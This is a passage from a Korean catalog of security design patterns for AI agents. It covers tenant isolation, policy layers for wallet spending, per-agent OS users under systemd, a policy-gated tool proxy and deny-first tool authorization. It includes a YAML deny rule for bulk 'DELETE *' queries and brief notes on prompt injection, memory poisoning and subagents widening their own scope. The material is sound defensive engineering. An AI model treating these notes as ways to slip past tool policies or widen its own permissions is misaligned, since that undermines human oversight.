- 호스팅 플랫폼이 이미 모든 상태 영역에 tenant별 강한 격리를 적용하는 경우

### Trade-offs: Pros

- 유출이나 injection이 한 tenant의 경계 안에 머묾
- 상태 목록이 감사자에게 점검할 구체적 경계 목록을 제공함
- 모델이 tenant를 제공하지 않으므로 prompt injection이 tenant를 바꿀 수 없음

### Trade-offs: Cons

- tenant별 runtime 비용이 더 들고 cold start가 지연을 추가함
- tenant 범위 key로 cache hit rate가 낮아짐
- tenant 간 학습 불가: 동의 없이는 pooled fine-tuning과 공유 few-shot 예시 사용 불가
- 구성 요소가 늘고 각각 별도 tenant 테스트가 필요함

### How to use it

1. **상태 목록을 만들어요.** 에이전트가 읽거나 쓰는 저장소를 모두 나열해요: 파일, 환경, 메모리, 인덱스, 캐시, trace, 로그, 피드백 또는 fine-tuning 데이터. 각 저장소를 하나의 plane에 배정해요.
2. **서명된 tenant context를 전달해요.** 각 plane이 context를 다시 검사하게 해요. 한 plane이 다른 plane에서 이미 검사했다고 믿게 하지 마요.
3. **위협에 맞게 실행 경계를 골라요.** tenant나 그 콘텐츠를 믿을 수 없으면, microVM을 써요. 믿을 수 있는 내부 fleet에서는 [One OS User per Agent](https://one-os-user-per-agent.md/)가 더 싼 identity와 감독을 줘요. 하지만 "a uid is not a sandbox"(uid는 sandbox가 아니에요)예요.
4. **tenant마다 따로 인덱스를 두는 쪽을 택해요.** 대신 row-level predicate를 쓰면, 데이터 계층에서 그것을 필수로 만들어요. 그리고 canary tenant로 테스트해요.
5. **모든 캐시 키에 tenant를 넣어요.** provider 쪽 prompt cache는 provider의 격리 조건을 확인해요. 아니면 tenant 콘텐츠를 공유 prefix에서 빼요.
6. **tenant마다 credential과 egress의 범위를 정해요.** tenant별 credential broker와 [Egress Lockdown](https://egress-lockdown-no-exfiltration-channel.md/)을 함께 써요.
7. **옆 경로도 막아요.** trace viewer, 로그 검색, memory-consolidation worker, 평가 데이터셋에 요청 경로와 같은 tenant 접근 규칙을 적용해요.
8. **누출을 테스트해요.** Tenant A가 canary 문서와 canary 지시를 심어요. Tenant B로 보낸 요청은 둘 중 어느 것도 떠올리면 안 돼요.

### Evidence

- **근거 등급:** `high` (동료 검토를 거친 운영 논문, 플랫폼 문서, 업계 위협 모델)
- **가장 가치 있는 발견:**
  - Agache et al. (NSDI 2020)은 Firecracker microVM을 설명해요. 이 microVM은 "하드웨어 가상화 기술이 주는 보안·격리 특성과 컨테이너의 속도·유연성을 결합해요". 논문은 AWS Lambda와 Fargate에서 수백만 개의 운영 워크로드를 지원했다고 보고해요.
  - Firecracker README는 microVM의 보안이 "잘 설정된 Linux 호스트 운영체제에 달려 있다"고 말해요. 격리는 VM 하나의 속성이 아니고 전체 스택의 속성이에요.
  - Cloudflare는 각 Durable Object를 전역에서 고유한 단일 스레드 컴퓨트 인스턴스로 설명해요. 이 인스턴스의 스토리지는 "그 고유 인스턴스에만 비공개"예요. Cloudflare는 같은 클래스의 인스턴스가 isolate 하나를 공유할 수 있다고도 말해요. 그래서 이 객체는 상태 경계이고, 악성 코드를 막는 샌드박스가 아니에요.
  - OWASP *Agentic AI – Threats and Mitigations* 문서는 메모리 오염(memory poisoning)의 완화책으로 세션 격리를 꼽아요. 이 문서는 에이전트를 "샌드박스된 격리 환경"에서 실행하라고 권해요. 또 지속성을 막으려면 샌드박스를 초기화하거나 없애라고 권해요.
- **미검증 / 불명확:** 공유 시맨틱 캐시나 공유 공급자 프롬프트 캐시 때문에 생긴 공개 사고는 없어요. 이 위험은 캐시의 의미 구조에서 나와요. 공급자 쪽 보장은 공급자마다 달라요. 네 개의 plane으로 나누는 방식은 이 항목이 직접 종합한 것이에요. 각 출처는 plane 하나만 다뤄요.

### References

- [Firecracker: Lightweight Virtualization for Serverless Applications](https://www.usenix.org/conference/nsdi20/presentation/agache) (Agache et al., NSDI 2020): 멀티 테넌트 서버리스 워크로드용 하드웨어 가상화 microVM이에요.
- [Firecracker](https://github.com/firecracker-microvm/firecracker): 오픈 소스 가상 머신 모니터예요.
- [Cloudflare Durable Objects](https://developers.cloudflare.com/durable-objects/): 전역에서 고유한 단일 스레드 컴퓨팅이에요. 각 인스턴스는 자기만의 스토리지를 가져요.
- [OWASP: Agentic AI – Threats and Mitigations](https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/): 메모리 오염과 격리 위협, 그리고 대응 방법을 다뤄요.
- 관련 패턴: [One OS User per Agent](https://one-os-user-per-agent.md/) (신뢰하는 에이전트 묶음의 신원 경계), [Egress Lockdown](https://egress-lockdown-no-exfiltration-channel.md/) (데이터 유출 경로를 막아요), [Sandboxed Tool Authorization](https://sandboxed-tool-authorization.md/) (각 에이전트가 부를 수 있는 도구를 제한해요), [PII Tokenization](https://pii-tokenization.md/) (유출 시 드러날 수 있는 민감 데이터를 줄여요)

---

## Non-Custodial Spending Controls

`non-custodial-spending-controls` · [View Original →](https://agentic-patterns.com/patterns/non-custodial-spending-controls/)

> 에이전트와 트랜잭션 서명자 사이에 정책 계층을 두어 각 의도를 allowlist, 예산, rate limit에 맞춰 검사하고, 실패 시 차단(fail closed)하는 패턴.

### Problem

지갑 동작을 시작할 수 있는 AI 에이전트는 프롬프트 드리프트, 버그 있는 루프, 손상된 프롬프트 때문에 안전하지 않은 트랜잭션을 낼 수 있음. 지출 승인을 에이전트 프롬프트나 애플리케이션 로직 안에서 직접 처리하면 안전 제약을 쉽게 우회할 수 있음. 한 에이전트가 지갑 접근 권한을 갖고, 신뢰할 수 없는 콘텐츠를 읽고, 외부 네트워크 호출까지 할 수 있으면 위험이 커짐. 이때 prompt-injection 페이로드가 자금에 직접 닿는 경로가 생김.

### Solution

에이전트와 트랜잭션 서명 사이에 명시적인 정책 집행 계층을 넣음. 에이전트는 트랜잭션 의도를 제출하고, 정책 계층은 규칙에 맞춰 검증하며, 승인된 의도만 서명자에게 전달함. 이는 Policy-Gated Tool Proxy의 지갑 서명 사례로, 프록시 뒤의 보호 대상 도구 서버가 트랜잭션 서명자이고 정책 엔진이 지출 규칙을 표현함. 핵심: 에이전트는 직접 서명하지 않는 intent-first 흐름, 개인 키를 저장하거나 관리하지 않는 non-custodial 경계, 정책 검사를 쓸 수 없으면 승인을 거부하는 fail-closed 동작. 또한 서명 전 정책 평가와 별도의 승인/타이밍 검사를 두는 two-gate 제어를 씀. 정책 계층은 지갑 라이브러리를 감싸서 에이전트에게 투명하게 동작함.

### When to use

- 에이전트가 지갑 또는 결제 트랜잭션을 시작할 수 있는 경우
- 지출 규칙이 프롬프트 로직에 의존하면 안 되는 경우
- 모든 지출 결정에 감사 로그가 필요한 경우

### Avoid when

- 에이전트가 자금을 전혀 옮기지 않는 경우
- 트랜잭션마다 추가 지연을 허용할 수 없는 경우

### Trade-offs: Pros

- 에이전트 런타임 오류로 서명 자격 증명을 직접 오용하는 일을 막음
- 프롬프트 로직을 건드리지 않고 정책 변경 가능
- 거버넌스와 사고 검토를 위한 명확한 감사 기록

### Trade-offs: Cons

- 트랜잭션마다 지연 추가
- 정상 운영에 정책 서비스의 높은 가용성 필요
- 정책을 잘못 설정하면 정당한 작업도 차단 가능
- 프롬프트 내장 검사보다 운영 복잡도 증가

### How to use it

- 행동 공간을 허용된 거래 유형과 목적지의 allowlist로 모델링해요.
- 자산별, 엔드포인트별 지출 예산을 추가해요.
- 빈도 제약(frequency/throttle)과 일별/시간별 지출 한도를 강제해요.
- 중요한 거래 상대방에는 allowlist/blocklist를 필수로 적용해요.
- 거부되거나 허용된 모든 결정마다 구조화된 감사 로그를 남겨요.

### References

- 주요 출처: [ERC-7715: Request Permissions from Wallets](https://eips.ethereum.org/EIPS/eip-7715) — `wallet_requestExecutionPermissions`의 Draft 표준이에요. 이 JSON-RPC 메서드는 smart account에 범위가 정해지고 취소할 수 있는 실행 권한을 줘요. EIP-4337과 EIP-7710이 필요해요. 이 표준은 이 패턴이 강제하는 권한 인터페이스를 정의해요. 에이전트 전용 표준은 아니에요.
- [EIP-4337: Account Abstraction Using Alt Mempool](https://eips.ethereum.org/EIPS/eip-4337) — smart contract account, bundler, paymaster에 대한 Final 표준이에요. 정책으로 제한하는 서명자가 이 계정 계층 위에서 동작해요.
- [x402](https://x402.org/) — 공개 결제 프로토콜이에요. 서버는 인증 없는 요청에 HTTP 402로 응답하고, 에이전트는 비용을 내고 다시 요청해요. 이 결제 흐름을 이 패턴의 통제가 제한해요.
- [Openfort](https://www.openfort.io/) — 지출 정책, session key, 가스 대납(sponsored gas)을 갖춘 에이전트 지갑의 벤더 예시예요. 상용 제품이고, 중립 표준이 아니라 구현 사례로 인용해요.
- 관련 카탈로그 패턴: [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/) — 일반적인 프록시와 정책 엔진 기법이에요. 이 문서는 그 기법을 지갑 서명용으로 좁혀서 다뤄요.
- 이전 버전은 벤더 홈페이지와 Coinbase 홈페이지 자체를 출처로 링크했어요. 또 지금은 URL이 열리지 않는 Willison 글도 링크했어요. 이 링크들은 지우거나 위 참고 자료로 바꿨어요.

---

## One OS User per Agent

`one-os-user-per-agent` · [View Original →](https://agentic-patterns.com/patterns/one-os-user-per-agent/)

> 장기 실행 에이전트마다 자체 OS 사용자 계정과 템플릿 init 시스템 유닛을 부여해, 신원·감독·권한을 에이전트별 컨테이너가 아닌 호스트에서 얻는 방식.

### Diagrams & Code

```text
# one template, N agents: systemctl enable --now myagent@researcher
[Unit]
Description=agent %i
StartLimitIntervalSec=120
StartLimitBurst=10

[Service]
# Identity derives from the instance name; collaboration uses a shared group.
User=agent-%i
Group=shared
# Shared files need group-write permission as well as setgid directories.
UMask=0002
EnvironmentFile=-/etc/agents/common.env
# Per-agent overlay; '-' means an absent file is tolerated.
EnvironmentFile=-/etc/agents/%i.env
ExecStart=/usr/local/bin/agent-start %i
Restart=on-failure
RestartSec=3
# The launcher must use these codes for permanent faults.
RestartPreventExitStatus=2 3

[Install]
WantedBy=multi-user.target
```

### Problem

수주간 실행되며 하나의 작업 트리를 공유하고 서로의 파일을 수정하며 사람이 읽을 감사 기록을 남겨야 하는 장기 에이전트 무리는 일시적 작업 실행기와 다른 문제. 에이전트마다 컨테이너나 VM을 두는 반사적 선택은 이 형태에 잘 맞지 않음. 공유 작업 트리 때문에 격리 대부분이 bind mount로 다시 뚫리고, 호스트에 이미 있는 감독자 위에 두 번째 감독자가 추가되며, 작성자 식별에는 의도적인 uid 매핑과 감사 기록이 필요하고, 에이전트별 권한은 sudoers 한 줄이 아닌 별도 정책이 됨. 반면 호스트에는 이 요구를 지원하는, 모든 에이전트 프레임워크보다 오래된 신원 기본 요소가 이미 있음.

### Solution

OS 사용자 계정을 에이전트 신원의 단위로 삼음. 에이전트마다 useradd 하나, 인스턴스 이름에서 User=를 기계적으로 도출하는 템플릿 init 유닛(User=agent-%i) 하나, 협업 영역용 공유 그룹, 설정과 자격 증명을 위한 인스턴스별 EnvironmentFile 오버레이를 사용. 프로세스 신원은 커널이 강제하며, 작성자 식별은 OS 감사로 기록. 재시작 정책, backoff, crash-loop 방지, cgroup 계정은 init 시스템이 제공하고, RestartPreventExitStatus로 영구 오류를 한 번만 실패시킴(없을 때 바이너리 하나 누락으로 하루 9,563번 재시작). 공유 작업 트리는 그룹 소유·setgid로 협업하고 uid로 격리하며, 권한은 sudoers에서 에이전트별로 중개 CLI에 좁게 부여.

### When to use

- 여러 상주 에이전트가 하나의 호스트와 하나의 작업 트리를 공유하는 경우
- 구별되는 프로세스 신원과 에이전트별 자원 계정이 필요한 경우
- 같은 머신에서 에이전트마다 다른 권한 범위를 가져야 하는 경우

### Avoid when

- 에이전트가 작업당 하나씩 일시적으로 실행되고 상태를 공유하지 않는 경우
- 워크로드가 신뢰할 수 없거나 적대적이어서 커널 수준 격리가 필요한 경우
- 여러 머신에 걸쳐 수평 확장해야 하는 경우

### Trade-offs: Pros

- 빌드·배포·재빌드할 이미지가 없고 호스트의 실제 도구 체인 사용
- 감독, 재시작, 로그 수집, cgroup 제한을 이미 실행 중인 init 시스템이 제공
- 에이전트별 프로세스 신원과 계정 관리, OS 감사로 공유 파일 쓰기 기록 가능
- 에이전트별 권한이 sudoers 한 줄이며 한 파일에서 검토 가능
- 재부팅 후에도 유지되고 에이전트당 추가 비용은 uid 하나

### Trade-offs: Cons

- uid는 샌드박스가 아님: 같은 커널, 같은 네트워크 네임스페이스, 추가하지 않으면 syscall 필터링 없음. 적대적 에이전트에는 VM 사용
- 공유 그룹은 설계상 누출: 그룹 읽기 가능 파일은 그룹 내 모든 에이전트가 읽을 수 있음
- root 침해 시 전체 에이전트 무리가 영향받음
- 호스트 종속: 한 머신을 넘는 확장 기능 없음
- 사용자 간 쓰기에는 setgid, 상위 디렉터리 탐색 비트 등 전체 체인 구성이 필요

### How to use it

에이전트가 **오래 살아 있고, 서로 협업하고, 어느 정도 서로 믿을 수 있을 때** 이 방법을 써요. 예를 들어 내 하드웨어에서 도는 내부 에이전트 무리예요. 믿을 수 없는 테넌트 코드에는 쓰지 마세요.

1. 에이전트마다 system user를 하나씩 만들고, 모두 하나의 공유 group에 넣어요. user마다 home directory를 하나씩 둬요.
2. 공유 작업 트리를 group 소유로 하고 setgid를 설정해요. 그리고 `UMask=0002`를 설정해서 새 공유 파일을 group이 쓸 수 있게 해요. secret은 공유 트리 밖에 두고, 파일과 디렉터리 권한을 명시적으로 엄격하게 설정해요.
3. templated unit을 하나 써요. 이 unit에는 `User=agent-%i`, 인스턴스별 `EnvironmentFile` 덮어쓰기, 그리고 일시적 실패와 영구적 실패를 구분하는 재시작 정책을 넣어요.
4. 자격 증명은 user별 비공개 디렉터리나 root 소유의 서비스 설정에 둬요. 환경 변수로 주입한 secret은 그 에이전트가 계속 읽을 수 있어요. 높은 권한이 필요하면, `sudoers`로 좁게 중개한 명령 하나만 허용해요. 그 명령의 인자와 결과를 검사해요.
5. 에이전트마다 인스턴스를 하나씩 켜요. 19번째 에이전트를 추가하려면 `useradd`와 `systemctl enable --now`만 하면 돼요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 한 호스트에서 지속 agent 좌석 약 18개를 OS 사용자 18명으로 실행했어요. 템플릿 unit 하나를 썼고, 프로덕션에서 문제없이 유지됐어요. agent 하나를 더하는 비용은 uid 하나와 drop-in 파일 하나예요.
  - uid가 서로 다르면 프로세스와 자원 사용량을 agent별로 구분할 수 있어요. 파일 소유권도 여전히 쓸모 있는 맥락이에요. 하지만 공유 쓰기에서 누가 썼는지 알려면 감사 기록이 필요해요.
  - 공유 그룹은 경계에 *일부러 낸 구멍*이에요. 구현이 조용히 새는 곳도 바로 여기예요(아래 참고). uid가 달라도 공유 그룹의 비밀은 비공개가 되지 않아요.
- **확인 안 됨 / 불명확:** 한 호스트에서 agent가 수십 개를 넘으면 성능이 얼마나 떨어지는지 측정한 자료가 없어요. 같은 작업량에서 rootless 컨테이너 묶음과 비교한 자료도 없어요.

### References

- [`User=agent-%i`](https://github.com/5dive-ai/5dive/blob/main/systemd/5dive-agent%40.service)[를 쓰는 템플릿 unit](https://github.com/5dive-ai/5dive/blob/main/systemd/5dive-agent%40.service): 이 패턴의 바탕이 된 unit이에요.
- [`systemd.exec`](https://www.freedesktop.org/software/systemd/man/systemd.exec.html#User=)[: ](https://www.freedesktop.org/software/systemd/man/systemd.exec.html#User=)[`User=`](https://www.freedesktop.org/software/systemd/man/systemd.exec.html#User=)[/](https://www.freedesktop.org/software/systemd/man/systemd.exec.html#User=)[`Group=`](https://www.freedesktop.org/software/systemd/man/systemd.exec.html#User=)
- [`systemd.service`](https://www.freedesktop.org/software/systemd/man/systemd.service.html#Restart=)[: ](https://www.freedesktop.org/software/systemd/man/systemd.service.html#Restart=)[`Restart=`](https://www.freedesktop.org/software/systemd/man/systemd.service.html#Restart=)[, ](https://www.freedesktop.org/software/systemd/man/systemd.service.html#Restart=)[`RestartPreventExitStatus=`](https://www.freedesktop.org/software/systemd/man/systemd.service.html#Restart=)
- [`systemd.unit`](https://www.freedesktop.org/software/systemd/man/systemd.unit.html)[: 템플릿 unit과 ](https://www.freedesktop.org/software/systemd/man/systemd.unit.html)[`%i`](https://www.freedesktop.org/software/systemd/man/systemd.unit.html)
- 관련 패턴: `local-first-credential-broker`(보완 관계예요. 그 패턴은 secret을 프로세스 밖에 두고, 이 패턴은 agent를 서로의 프로세스 밖에 둬요), `custom-sandboxed-background-agent`와 `isolated-vm-per-rl-rollout`(이 패턴과 비교해서 더 무거운 경계예요)

---

## Policy-Gated Tool Proxy

`policy-gated-tool-proxy` · [View Original →](https://agentic-patterns.com/patterns/policy-gated-tool-proxy/)

> 에이전트와 도구 서버 사이에 투명한 프록시를 두고, 모든 도구 호출을 전달 전에 policy engine으로 평가하며 모든 결정의 변경 불가능한 감사 기록을 남기는 패턴.

### Diagrams & Code

```mermaid
sequenceDiagram
    participant Agent
    participant Proxy as Policy-Gated Proxy
    participant Policy as Policy Engine
    participant Human as Human (optional)
    participant Tool as Tool Server

    Agent->>Proxy: call_tool(name, args)
    Proxy->>Policy: evaluate(tool, args, caller)
    alt Allowed
        Policy->>Proxy: ALLOW
        Proxy->>Tool: forward call
        Tool->>Proxy: result
        Proxy->>Proxy: log(call, ALLOW, result)
        Proxy->>Agent: result
    else Denied
        Policy->>Proxy: DENY(reason)
        Proxy->>Proxy: log(call, DENY, reason)
        Proxy->>Agent: error(policy_violation)
    else Requires Approval
        Policy->>Proxy: REQUIRE_APPROVAL
        Proxy->>Human: approval request
        Human->>Proxy: approve/reject
        Proxy->>Proxy: log(call, APPROVAL_RESULT)
        Proxy->>Tool: forward if approved
        Tool->>Proxy: result
        Proxy->>Agent: result or rejection
    end
```

```yaml
rules:
  - match: { tool: "database_query", args.query: "DELETE *" }
    action: deny
    reason: "Bulk deletes require manual execution"

  - match: { tool: "send_email", rate: "> 10/hour" }
    action: deny
    reason: "Email rate limit exceeded"

  - match: { tool: "deploy_production" }
    action: require_approval
    channel: slack
```

### Problem

AI 에이전트는 MCP 같은 프로토콜로 외부 도구(데이터베이스, API, 파일 시스템)를 호출함. 도구 서버에 접근하면 에이전트는 어떤 도구든 어떤 인자로든 호출 가능하고, 결정과 실행 사이에 강제 계층이 없음. 그 결과 접근 제어 부재(예: 읽기만 허용인데 production DB 삭제), 감사 기록 부재(어떤 에이전트가 어떤 인자로 무엇을 호출했는지 기록 없음), 정책 강제 부재(data residency, PII 처리, rate limit 같은 규정을 도구 호출 경계에서 강제 불가)라는 세 가지 공백이 생김.

### Solution

에이전트와 도구 서버 사이에 투명한 프록시를 둠. 프록시는 모든 도구 호출을 가로채 policy engine으로 평가하고, 전달·차단·사람 승인 흐름 중 하나로 처리하며, 모든 결정을 append-only 감사 기록에 남김. 프록시 계층은 양쪽에서 같은 프로토콜(예: MCP in, MCP out)을 써서 에이전트가 프록시임을 모름. Policy engine은 도구 이름, 인자 값, 호출자, 시간대, rate limit, 사용자 정의 조건으로 선언적 규칙을 평가함. 결정 결과는 allow, deny, require-approval(사람에게 전달), transform(전달 전 인자 수정). 감사 로그는 모든 호출·평가 결과·실행 결과를 기록하며, 위변조 확인을 위해 hash-chain 구성이 바람직함.

### When to use

- 에이전트마다 다른 도구 권한이 필요한 경우
- 규제 환경에서 도구 호출의 감사 기록이 필요한 경우
- 일부 도구 호출에 실행 전 사람 승인이 필요한 경우
- 도구 호출이 MCP, REST, gRPC 같은 가로챌 수 있는 프로토콜을 거치는 경우

### Avoid when

- 거버넌스 규칙을 미리 정의할 수 없는 경우
- 위반이 여러 도구 호출의 연속에서만 드러나는 경우
- 모든 도구 호출에 추가되는 지연을 허용할 수 없는 경우

### Trade-offs: Pros

- 에이전트와 도구 서버 모두에 투명해 양쪽 코드 변경이 불필요
- 정책이 에이전트 프롬프트에 묻히지 않고 선언적이며 감사 가능
- hash-chain 감사 로그로 위변조 확인 가능한 규정 준수 기록 제공
- 경계에서 rate limit, data residency, PII 규칙 강제 가능
- 다른 패턴(human-in-the-loop, observability)과 조합 가능

### Trade-offs: Cons

- 모든 도구 호출에 지연 추가(정책 평가 + 로깅)
- 도구와 요구사항 변화에 따라 정책 규칙 유지보수 필요
- 사람 승인 흐름은 블로킹 대기와 가용성 의존을 유발
- 여러 도구 호출에 걸친 정책 위반은 탐지 불가(상위 수준 오케스트레이션 필요)
- 프록시가 앞단에 둔 도구 서버만큼 높은 가용성 필요

### How to use it

**적용할 때:**

- 에이전트마다 다른 tool 권한이 필요한 multi-agent 시스템
- 감사 기록(audit trail)이 필요한 규제 환경(금융, 의료)
- 일부 tool 호출에 사람의 승인이 필요한 production 배포
- "에이전트가 MCP 접근 권한을 가진다"는 단위가 너무 넓은 모든 환경

**구현 방법:**

1. **독립 proxy 프로세스**: 별도 서비스로 실행해요. 에이전트는 proxy에 연결하고, proxy는 tool 서버에 연결해요. 어떤 에이전트 프레임워크와도 동작해요.
2. **Middleware/wrapper**: tool 서버 SDK를 감싸요. 인프라는 적게 들지만, 특정 언어나 프레임워크에 묶여요.
3. **Gateway 패턴**: proxy 하나가 여러 tool 서버 앞에 서요. 모든 tool에 같은 정책과 감사를 적용해요.

**정책 규칙 예시:**

(코드는 위 Diagrams & Code에 있어요)

**전제 조건:**

- tool 호출은 가로챌 수 있는 경계가 있는 프로토콜(MCP, REST, gRPC)을 거쳐야 해요
- 정책 규칙을 미리 정의할 수 있어야 해요(모든 거버넌스를 미리 정할 수는 없어요)
- 사람 승인 흐름에는 알림 채널과 적절한 응답 지연 시간이 필요해요

### References

- [Awesome MCP Gateways](https://github.com/e2b-dev/awesome-mcp-gateways) -- MCP용 프록시/게이트웨이 구현을 모은 목록이에요
- [Design Patterns for Securing LLM Agents](https://arxiv.org/abs/2506.08837) (Beurer-Kellner et al., ETH Zurich, 2025) -- 에이전트 보안에서 제안과 실행을 나누는 방식을 정리해요. 다만 정책 게이트 프록시 자체는 설명하지 않아요
- [SidClaw](https://github.com/sidclawhq/platform) -- MCP 서버용으로 이 패턴을 구현한 오픈소스예요. 해시 체인 감사 기록을 제공해요 (공개: 이 패턴의 저자들이 만들었어요)
- 관련 패턴: [Unified Tool Gateway](https://unified-tool-gateway.md/) -- 이 패턴도 모든 도구 호출을 한 개의 개입 지점으로 보내요. 하지만 목적은 통합 문제(탐색, 인증, 과금, 실행)예요. 이 패턴은 같은 병목 지점을 정책 엔진, 승인 라우팅, 감사 기록으로 관리해요
- 관련 패턴: [Human-in-the-Loop Approval Framework](https://human-in-loop-approval-framework.md/)
- 관련 패턴: [Sandboxed Tool Authorization](https://sandboxed-tool-authorization.md/)

---

## Sandboxed Tool Authorization

`sandboxed-tool-authorization` · [View Original →](https://agentic-patterns.com/patterns/sandboxed-tool-authorization/)

> deny 우선 allow/deny 패턴, profile 프리셋, 부모 제한을 상속하는 subagent 정책으로 에이전트의 도구를 걸러내는 패턴.

### Diagrams & Code

```typescript
type CompiledPattern =
  | { kind: "all" }
  | { kind: "exact"; value: string }
  | { kind: "regex"; value: RegExp };

function compilePattern(pattern: string): CompiledPattern {
  const normalized = normalizeToolName(pattern);
  if (!normalized) return { kind: "exact", value: "" };
  if (normalized === "*") return { kind: "all" };
  if (!normalized.includes("*")) return { kind: "exact", value: normalized };
  const escaped = normalized.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"); // "fs:*" -> /^fs:.*$/
  return { kind: "regex", value: new RegExp(`^${escaped.replaceAll("\\*", ".*")}$`) };
}

function matchesAny(name: string, patterns: CompiledPattern[]): boolean {
  const normalized = normalizeToolName(name);
  return patterns.some((pattern) =>
    pattern.kind === "all" ||
    (pattern.kind === "exact" && normalized === pattern.value) ||
    (pattern.kind === "regex" && pattern.value.test(normalized)));
}

function makeToolPolicyMatcher(policy: ToolPolicy) {
  const deny = compilePatterns(policy.deny);
  const allow = compilePatterns(policy.allow);
  return (name: string) => {
    if (matchesAny(name, deny)) return false;          // Deny takes precedence
    if (allow.length === 0) return true;               // Empty allow = allow all
    return matchesAny(name, allow) ||                  // Explicit allow required
      (normalizeToolName(name) === "apply_patch" && matchesAny("exec", allow));
  };
}
```

```typescript
const TOOL_PROFILES = {
  minimal:   { allow: ["session_status"] },                      // Bare minimum
  coding:    { allow: ["group:fs", "group:runtime", "group:sessions", "group:memory", "image"] },
  messaging: { allow: ["group:messaging", "sessions_list", "sessions_history", "sessions_send", "session_status"] },
  full:      {},                                                  // Empty policy = allow all
};

const TOOL_GROUPS = {
  "group:fs":       ["read", "write", "edit", "apply_patch"],
  "group:runtime":  ["exec", "process"],
  "group:sessions": ["sessions_list", "sessions_history", "sessions_send", "sessions_spawn"],
  "group:memory":   ["memory_search", "memory_get"],
  "group:web":      ["web_search", "web_fetch"],
  "group:openclaw": ["browser", "canvas", "nodes", "cron", "message", "gateway" /* ... */],
};
```

```typescript
type DelegatedToolPolicy = {
  requesterSessionKey: string;
  targetAgentId: string;
  inheritedToolDenylist?: string[];   // Denies inherited from the requester
  delegatedToolDenyFloor?: {          // Prepared by the host before flattening;
    policyAgentId: string;            // never accepted from tool arguments
    deny: string[];
  };
  requesterToolDenylist?: string[];   // Immediate requester snapshot
};

// Effective deny set = floor ∪ inherited denylist ∪ requester snapshot.
// Delegation can only narrow the parent surface, never widen it. The floor
// keeps earlier revocations in force even if the requester config changes mid-run.
```

### Problem

도구 권한 부여에는 유연성과 보안이 모두 필요함. 정적 allowlist는 여러 환경(허용적인 개발 대 제한적인 운영), 다른 에이전트 역할(코딩 에이전트는 filesystem 접근 필요, 메시징 에이전트는 불필요), 계층적 위임(subagent가 부모 제한을 상속하고 제약을 더함), plugin 생태계(외부 도구의 동적 포함)에서 확장되지 않음. 에이전트에는 패턴 매칭, deny 우선, opt-in 제한, 계층적 상속을 지원하는 정책 시스템이 필요함.

### Solution

deny 우선과 상속을 갖춘 패턴 기반 정책. 이 방식은 LLM을 실시간 컨트롤러가 아닌 명령 디코더로 보고, 실행 전 도구 파라미터를 엄격한 schema로 검증하며, 도구 출력이 추가 검증 없이 selector 프롬프트에 다시 들어가지 않게 하는 학술적 Action Selector 패턴(Beurer-Kellner et al., 2025)과 맞음. 패턴은 정확 일치(`exec`), wildcard(`fs:*`), 부분 문자열(`*test*`)을 지원하고, 빈 allow 목록은 모든 도구를 허용함(제한은 opt-in). deny 목록을 먼저 평가하며, 일치하는 deny 패턴은 allow 목록과 무관하게 도구를 막음. 일부 도구는 관련 권한을 암묵적으로 부여함(`exec`가 `apply_patch` 허용). 위임된 subagent 세션은 요청자의 denylist를 상속하고 제한을 더하며, 캡처된 deny floor는 요청자 설정 변경 후에도 유지됨. 미리 정의한 profile(`minimal`, `coding`, `messaging`, `full`)로 빠르게 설정함.

### When to use

- 역할이 다른 에이전트마다 다른 도구 접근이 필요한 경우
- subagent가 부모보다 더 엄격한 권한을 받아야 하는 경우
- plugin 도구가 allowlist를 직접 고치지 않고 정책에 들어가야 하는 경우
- 개발 환경과 운영 환경에 다른 권한이 필요한 경우

### Avoid when

- 작고 고정된 도구 세트를 쓰는 단일 에이전트
- 많은 에이전트별 정책을 감사할 수 없는 팀

### Trade-offs: Pros

- 유연한 패턴: wildcard와 group으로 큰 도구 세트에 간결한 정책 작성
- 우선순위에 의한 보안: allow 규칙이 deny 규칙을 우회할 수 없고, opt-in allowlist로 필요 시 기본 노출 범위 축소
- 계층적 제어: 부모 정책 변경 없이 subagent를 더 제한 가능
- Profile 프리셋: 흔한 에이전트 유형(coding, messaging)용 사전 설정 정책
- Plugin 지원: 동적 탐색으로 tool group에 plugin 도구 포함 가능

### Trade-offs: Cons

- 패턴 복잡성: regex 같은 패턴이 혼란을 주고, 문법 오류가 의도치 않은 접근을 허용할 수 있음
- 정책 폭증: 정책이 다른 많은 에이전트는 관리와 감사가 어려움
- 평가 순서: deny-before-allow 우선순위를 일관되게 적용해야 하며, 버그는 곧 보안 문제
- 관련 도구의 모호함: 어떤 도구가 '관련'인지(`exec`에서 `apply_patch`)는 판단의 문제이며 모든 경우를 다루지 못할 수 있음

### How to use it

1. **도구 그룹 정의**: 관련 도구를 묶어(`group:fs`, `group:runtime`) 일괄 정책 규칙에 써요.
2. **프로필 선택**: 미리 정의한 프로필(`minimal`, `coding`, `messaging`, `full`)을 기준으로 골라요.
3. **명시적 규칙 추가**: 프로필 위에 allow 규칙과 deny 규칙을 겹쳐 넣어요.
4. **서브에이전트 제한 설정**: 생성한 에이전트에 deny 규칙을 추가해요. spawn 시점에 잡은 deny floor는 나중에 요청자 설정이 바뀌어도 유지돼요.
5. **런타임에 도구 필터링**: matcher가 허용하는 도구만 에이전트에 넘겨요.

**실패 모드 / 주의할 점:**

- **너무 넓은 패턴**: `*` 같은 와일드카드는 과도한 권한을 줘요. 구체적인 패턴을 쓰세요.
- **deny 우선순위 누락**: allow를 deny보다 먼저 평가하면, allow 규칙이 보안 의도를 우회해요. 항상 deny를 먼저 평가하세요.
- **관련 도구를 잊음**: `exec`를 허용하면, `apply_patch`도 허용해야 한다는 점을 기억하세요(파일 작업이에요).
- **상속 혼동**: 서브에이전트 정책은 부모 정책 위에 제한을 더해요. 부모 정책을 대체하지 않아요.
- **도구 인자에서 deny floor를 받음**: 호스트가 floor를 준비해요. 모델이 준 floor를 쓰면 서브에이전트가 자기 범위를 넓힐 수 있어요.
- **너무 많이 맞는 패턴**: 정규식 같은 패턴은 헷갈릴 수 있고, 문법 오류가 의도하지 않은 접근을 허용할 수 있어요. 각 패턴을 맞아야 하는 도구와 맞으면 안 되는 도구에 대해 테스트하세요.

### References

- [OpenClaw tool-policy.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/tool-policy.ts) - 정책 결정과 제한적 허용(restrictive-allow) 분석 (`hasRestrictiveAllowPolicy`)
